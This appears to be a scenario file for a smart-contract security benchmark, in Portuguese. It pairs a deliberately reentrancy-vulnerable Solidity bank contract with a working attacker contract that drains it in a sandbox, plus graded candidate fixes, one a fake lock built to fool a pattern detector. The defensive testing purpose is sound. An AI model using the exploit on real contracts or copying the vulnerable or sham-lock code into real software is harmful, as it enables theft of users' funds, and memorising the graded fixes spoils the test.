import { formatEther } from 'viem';
import type { ExploitResult } from '../types';
import { Sandbox, type CompiledContract } from '../evm/sandbox';
import { formatEth } from '../util/text';
import { candidate, edit, gained, type RegressionCheck, type ScenarioDefinition } from './definition';

const ID = 'reentrancy-bank';

const SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @title BancoDAO — cofre comunitário de depósitos em ETH
/// @notice Cada pessoa deposita ETH e pode sacar o próprio saldo a qualquer momento.
contract BancoDAO {
    /// Saldo depositado por cada endereço.
    mapping(address => uint256) public balances;

    /// Deposita ETH na conta de quem chama.
    function deposit() external payable {
        require(msg.value > 0, "deposito vazio");
        balances[msg.sender] += msg.value;
    }

    /// Saca \`amount\` wei do próprio saldo.
    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "saldo insuficiente");

        // Envia o ETH para quem pediu o saque.
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "falha no envio");

        // Debita o saldo. O require acima garante que não há underflow,
        // então o bloco unchecked economiza gás.
        unchecked {
            balances[msg.sender] -= amount;
        }
    }

    /// Total de ETH guardado no banco.
    function totalDeposits() external view returns (uint256) {
        return address(this).balance;
    }
}
`;

const ATTACKER = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBancoDAO {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

/// @notice Contrato do atacante: a cada ETH recebido, reentra em withdraw().
contract Atacante {
    IBancoDAO public immutable banco;
    address payable public immutable dono;
    uint256 public fatia;

    constructor(address alvo) {
        banco = IBancoDAO(alvo);
        dono = payable(msg.sender);
    }

    /// Deposita uma isca e pede o saque; o receive() faz o resto.
    function atacar() external payable {
        fatia = msg.value;
        banco.deposit{value: msg.value}();
        banco.withdraw(msg.value);
        dono.transfer(address(this).balance);
    }

    /// Chamado a cada envio do banco: enquanto houver ETH lá, saca de novo
    /// (o saldo do atacante ainda não foi debitado).
    receive() external payable {
        if (address(banco).balance >= fatia) {
            banco.withdraw(fatia);
        }
    }
}
`;

const WITHDRAW_ORIGINAL = `    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "saldo insuficiente");

        // Envia o ETH para quem pediu o saque.
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "falha no envio");

        // Debita o saldo. O require acima garante que não há underflow,
        // então o bloco unchecked economiza gás.
        unchecked {
            balances[msg.sender] -= amount;
        }
    }`;

const STATE = `    mapping(address => uint256) public balances;
`;

const CORRECT = edit(SOURCE, [
  [
    STATE,
    `    mapping(address => uint256) public balances;

    /// Trava de reentrância.
    bool private locked;

    /// Impede que uma função seja reentrada enquanto ainda está executando.
    modifier nonReentrant() {
        require(!locked, "reentrancia bloqueada");
        locked = true;
        _;
        locked = false;
    }
`,
  ],
  [
    WITHDRAW_ORIGINAL,
    `    function withdraw(uint256 amount) external nonReentrant {
        require(balances[msg.sender] >= amount, "saldo insuficiente");

        // Checks-effects-interactions: debita o saldo ANTES de enviar o ETH.
        balances[msg.sender] -= amount;

        // Envia o ETH para quem pediu o saque.
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "falha no envio");
    }`,
  ],
]);

const CAMOUFLAGED = edit(SOURCE, [
  [
    STATE,
    `    mapping(address => uint256) public balances;

    /// Trava de reentrância.
    bool private locked;

    /// Marca a função como "em execução" enquanto ela roda.
    modifier nonReentrant() {
        locked = true;
        _;
        locked = false;
    }
`,
  ],
  ['    function withdraw(uint256 amount) external {', '    function withdraw(uint256 amount) external nonReentrant {'],
]);

const BREAKS = edit(SOURCE, [
  [
    WITHDRAW_ORIGINAL,
    `    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "saldo insuficiente");

        // A chamada externa foi removida para eliminar a reentrância.
        balances[msg.sender] -= amount;
    }`,
  ],
]);

const DOES_NOT_COMPILE = edit(SOURCE, [
  [
    WITHDRAW_ORIGINAL,
    `    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "saldo insuficiente");

        // Debita antes de enviar (checks-effects-interactions).
        balances[msg.sender] -= amount;
        msg.sender.transfer(amount);
    }`,
  ],
]);

async function exploit(
  victim: CompiledContract,
  attacker: CompiledContract,
  target: ExploitResult['target'],
): Promise<ExploitResult> {
  const sb = await Sandbox.create();
  const deployer = await sb.account('banco:deployer', 1);
  const alice = await sb.account('banco:alice', 50);
  const bob = await sb.account('banco:bob', 50);
  const mallory = await sb.account('banco:atacante', 1);
  const log: string[] = [];

  const bank = await sb.deploy(deployer, victim);
  if (!bank.address) throw new Error(`deploy do BancoDAO falhou: ${bank.outcome.reason}`);
  await sb.transact(alice, bank.address, victim.abi, 'deposit', [], 10);
  await sb.transact(bob, bank.address, victim.abi, 'deposit', [], 20);
  const victimBefore = await sb.balanceEth(bank.address);
  log.push(`Alice deposita 10 ETH e Bob deposita 20 ETH no BancoDAO (saldo: ${formatEth(victimBefore)}).`);

  const malloryBefore = await sb.balanceEth(mallory);
  const evil = await sb.deploy(mallory, attacker, [bank.address]);
  if (!evil.address) throw new Error(`deploy do Atacante falhou: ${evil.outcome.reason}`);
  log.push('O atacante implanta o contrato Atacante e chama atacar() com 1 ETH de isca.');
  const tx = await sb.transact(mallory, evil.address, attacker.abi, 'atacar', [], 1);

  const victimAfter = await sb.balanceEth(bank.address);
  const profit = gained((await sb.balanceEth(mallory)) + (await sb.balanceEth(evil.address)), malloryBefore);
  if (tx.ok) {
    log.push('O banco envia o ETH antes de debitar o saldo; o receive() do atacante reentra em withdraw().');
  } else {
    log.push(`A transação de ataque reverteu: ${tx.reason}.`);
  }
  log.push(`Resultado: BancoDAO ${formatEth(victimBefore)} → ${formatEth(victimAfter)}; lucro do atacante: ${formatEth(profit)}.`);
  return {
    target,
    succeeded: profit > 0,
    reverted: !tx.ok,
    victim: 'BancoDAO',
    victimBalanceBeforeEth: victimBefore,
    victimBalanceAfterEth: victimAfter,
    attackerProfitEth: profit,
    log,
  };
}

async function regression(victim: CompiledContract): Promise<RegressionCheck[]> {
  const sb = await Sandbox.create();
  const deployer = await sb.account('banco:deployer', 1);
  const alice = await sb.account('banco:alice', 50);
  const bob = await sb.account('banco:bob', 50);
  const checks: RegressionCheck[] = [];
  const bank = await sb.deploy(deployer, victim);
  if (!bank.address) return [{ name: 'Implantar o BancoDAO', ok: false, detail: bank.outcome.reason ?? 'falhou' }];
  const at = bank.address;
  const balanceOf = async (who: `0x${string}`) => Number(formatEther((await sb.read(at, victim.abi, 'balances', [who])) as bigint));

  const d1 = await sb.transact(alice, at, victim.abi, 'deposit', [], 10);
  const d2 = await sb.transact(bob, at, victim.abi, 'deposit', [], 20);
  const held = await sb.balanceEth(at);
  checks.push({
    name: 'Alice deposita 10 ETH e Bob deposita 20 ETH',
    ok: d1.ok && d2.ok && held === 30,
    detail: d1.ok && d2.ok ? `banco guarda ${formatEth(held)}` : `depósito recusado: ${d1.reason ?? d2.reason}`,
  });

  const aliceBefore = await sb.balanceEth(alice);
  const w1 = await sb.transact(alice, at, victim.abi, 'withdraw', [4n * 10n ** 18n]);
  const received = gained(await sb.balanceEth(alice), aliceBefore);
  let recorded = Number.NaN;
  try {
    recorded = await balanceOf(alice);
  } catch {
    // getter ausente: o check abaixo falha com a mensagem adequada
  }
  checks.push({
    name: 'Alice saca 4 ETH e recebe o valor',
    ok: w1.ok && received === 4 && recorded === 6,
    detail: !w1.ok
      ? `saque recusado: ${w1.reason}`
      : `Alice recebeu ${formatEth(received)}; saldo registrado: ${Number.isNaN(recorded) ? 'balances() indisponível' : formatEth(recorded)}`,
  });

  const bobBefore = await sb.balanceEth(bob);
  const w2 = await sb.transact(bob, at, victim.abi, 'withdraw', [20n * 10n ** 18n]);
  const bobReceived = gained(await sb.balanceEth(bob), bobBefore);
  checks.push({
    name: 'Bob saca todo o seu saldo (20 ETH)',
    ok: w2.ok && bobReceived === 20,
    detail: w2.ok ? `Bob recebeu ${formatEth(bobReceived)}` : `saque recusado: ${w2.reason}`,
  });

  const over = await sb.transact(alice, at, victim.abi, 'withdraw', [7n * 10n ** 18n]);
  checks.push({
    name: 'Saque acima do saldo é recusado',
    ok: !over.ok,
    detail: over.ok ? 'o banco pagou 7 ETH a quem tinha 6 ETH' : `recusado: ${over.reason}`,
  });

  const w3 = await sb.transact(alice, at, victim.abi, 'withdraw', [6n * 10n ** 18n]);
  const left = await sb.balanceEth(at);
  checks.push({
    name: 'Alice saca o restante e o banco fecha zerado',
    ok: w3.ok && left === 0,
    detail: w3.ok ? `saldo final do banco: ${formatEth(left)}` : `saque recusado: ${w3.reason}`,
  });
  return checks;
}

export const reentrancyBank: ScenarioDefinition = {
  attackerContractName: 'Atacante',
  exploit,
  regression,
  scenario: {
    id: ID,
    title: 'Banco DAO',
    subtitle: 'Reentrância no saque — a falha do ataque à The DAO (2016)',
    swcId: 'SWC-107',
    vulnerabilityClass: 'Reentrância',
    description:
      'Banco comunitário em que cada pessoa deposita e saca o próprio saldo. O saque envia o ETH antes de debitar o saldo, ' +
      'então um contrato atacante pode reentrar em withdraw() e sacar o mesmo saldo várias vezes.',
    story:
      'Alice e Bob depositam 30 ETH. Um atacante entra com 1 ETH, pede o saque e, a cada ETH recebido, pede de novo — ' +
      'antes de o banco anotar o débito. Em uma única transação o banco é esvaziado: o mesmo padrão que derrubou a The DAO em 2016.',
    filename: 'BancoDAO.sol',
    contractName: 'BancoDAO',
    source: SOURCE,
    attackerSource: ATTACKER,
    candidates: [
      candidate(
        ID,
        'correct',
        'Correção CEI + trava de reentrância',
        'Debita o saldo antes de enviar o ETH (checks-effects-interactions) e adiciona uma trava nonReentrant que de fato ' +
          'verifica o estado. Compila, o detector não acusa mais, o ataque falha e usuários honestos continuam sacando.',
        CORRECT,
      ),
      candidate(
        ID,
        'camouflaged',
        'Trava de fachada (camuflada)',
        'Adiciona um modificador chamado nonReentrant, mas ele só marca a trava e nunca a verifica; o envio continua antes ' +
          'do débito. O detector de padrões confia no nome do modificador e não acusa nada — mas o ataque reexecutado na EVM ' +
          'continua drenando o banco.',
        CAMOUFLAGED,
      ),
      candidate(
        ID,
        'breaks_functionality',
        'Remove o envio de ETH',
        'Elimina a chamada externa: não há mais reentrância e o detector fica satisfeito, mas o saque apenas debita o saldo ' +
          'e não paga ninguém. O ataque falha — e os testes de regressão mostram que Alice e Bob não recebem o próprio dinheiro.',
        BREAKS,
      ),
      candidate(
        ID,
        'does_not_compile',
        'CEI com transfer() inválido',
        'Reordena corretamente o débito, mas usa msg.sender.transfer(): em Solidity 0.8, msg.sender não é address payable. ' +
          'O compilador rejeita a correção.',
        DOES_NOT_COMPILE,
      ),
      candidate(
        ID,
        'unchanged',
        'Sem alteração',
        'Devolve o contrato original. Serve de controle: o detector ainda acusa a reentrância e o ataque ainda funciona.',
        SOURCE,
      ),
    ],
  },
};
